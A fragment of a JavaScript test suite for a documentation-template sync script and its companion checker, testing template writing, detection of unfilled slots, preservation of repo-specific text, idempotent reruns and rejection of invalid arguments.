  it("lays every owed template, and the filled result passes the check", () => {
    const dir = tmp("sync-docs-")
    const r = node("sync-docs.mjs", dir, {}, [dir, ...DOCS])
    expect(r.code).toBe(0)
    for (const t of Object.values(MANIFEST))
      expect(r.out).toContain(`wrote ${t.path}`)
    const unfilled = node("check-docs.mjs", dir, { OWED: DOCS.join(" ") })
    expect(unfilled.code).toBe(1)
    expect(unfilled.out).toMatch(/is not filled in/)
    fill(dir)
    const filled = node("check-docs.mjs", dir, { OWED: DOCS.join(" ") })
    expect(filled.out).not.toContain("::error")
    expect(filled.code).toBe(0)
  })

  it("keeps a repo's slot text, puts a stray line in an unsorted block, and changes nothing on a second run", () => {
    const dir = tmp("sync-docs-")
    node("sync-docs.mjs", dir, {}, [dir, "testing"])
    fill(dir, ["testing"])
    const p = join(dir, MANIFEST.testing.path)
    writeFileSync(p, `${readFileSync(p, "utf8")}\nA line of my own.\n`)
    expect(node("sync-docs.mjs", dir, {}, [dir, "testing"]).out).toContain(
      `wrote ${MANIFEST.testing.path}`,
    )
    const text = readFileSync(p, "utf8")
    expect(text).toContain("This repo's own facts.")
    expect(text).toMatch(
      /<!-- unsorted -->\n\nA line of my own\.\n\n<!-- \/unsorted -->/,
    )
    const again = node("sync-docs.mjs", dir, {}, [dir, "testing"])
    expect(again.code).toBe(0)
    expect(again.out).toBe("")
    expect(readFileSync(p, "utf8")).toBe(text)
  })

  it("refuses a doc that is not a template, and a call with no checkout", () => {
    const dir = tmp("sync-docs-")
    expect(node("sync-docs.mjs", dir, {}, [dir, "roadmap"]).code).toBe(2)
    expect(node("sync-docs.mjs", dir, {}, []).code).toBe(2)
  })
})
